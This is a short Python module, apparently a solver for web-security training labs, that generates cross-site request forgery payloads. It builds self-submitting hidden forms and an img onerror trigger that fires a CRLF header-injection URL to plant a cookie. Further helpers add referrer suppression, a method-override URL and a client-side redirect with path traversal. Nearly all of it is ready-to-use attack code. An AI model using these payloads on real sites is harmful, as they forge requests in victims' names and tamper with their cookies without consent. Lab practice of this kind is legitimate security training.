from __future__ import annotations

from urllib.parse import quote, urlencode

AUTO = "<script>document.forms[0].submit();</script>"
IMG = '<img src="{src}" onerror="document.forms[0].submit();">'
INJECT = "{lab}{path}%0d%0aSet-Cookie:%20{name}={value}%3b%20SameSite=None"
NAV = '<script>document.location = "{url}"</script>'
META = '<meta name="referrer" content="{policy}">'


def form_html(
    lab: str,
    action: str,
    fields: dict[str, str],
    *,
    method: str = "POST",
    token_name: str = "csrf",
    token_value: str | None = None,
    inject_name: str | None = None,
    inject_value: str | None = None,
    inject_path: str = "/?search=test",
    referrer: str | None = None,
    prefix: str = "",
) -> str:
    inputs = [f'<input type="hidden" name="{n}" value="{v}">' for n, v in fields.items()]
    if token_value is not None:
        inputs.append(f'<input type="hidden" name="{token_name}" value="{token_value}">')
    head = (META.format(policy=referrer) if referrer is not None else "") + prefix
    form = f'<form method="{method}" action="{lab}{action}">' + "".join(inputs) + "</form>"
    if inject_name is not None:
        src = INJECT.format(lab=lab, path=inject_path, name=inject_name, value=inject_value)
        return head + form + IMG.format(src=src)
    return head + form + AUTO


def nav_html(url: str) -> str:
    return NAV.format(url=url)


def method_override_url(lab: str, action: str, fields: dict[str, str]) -> str:
    qs = urlencode({**fields, "_method": "POST"})
    return f"{lab}{action}?{qs}"


def client_redirect_url(lab: str, action: str, fields: dict[str, str], *, redirect: str, redirect_param: str, traversal: str) -> str:
    query = "%26".join(f"{k}={quote(v)}" for k, v in fields.items())
    target = f"{traversal}{action}?{query}"
    return f"{lab}{redirect}?{redirect_param}={target}"
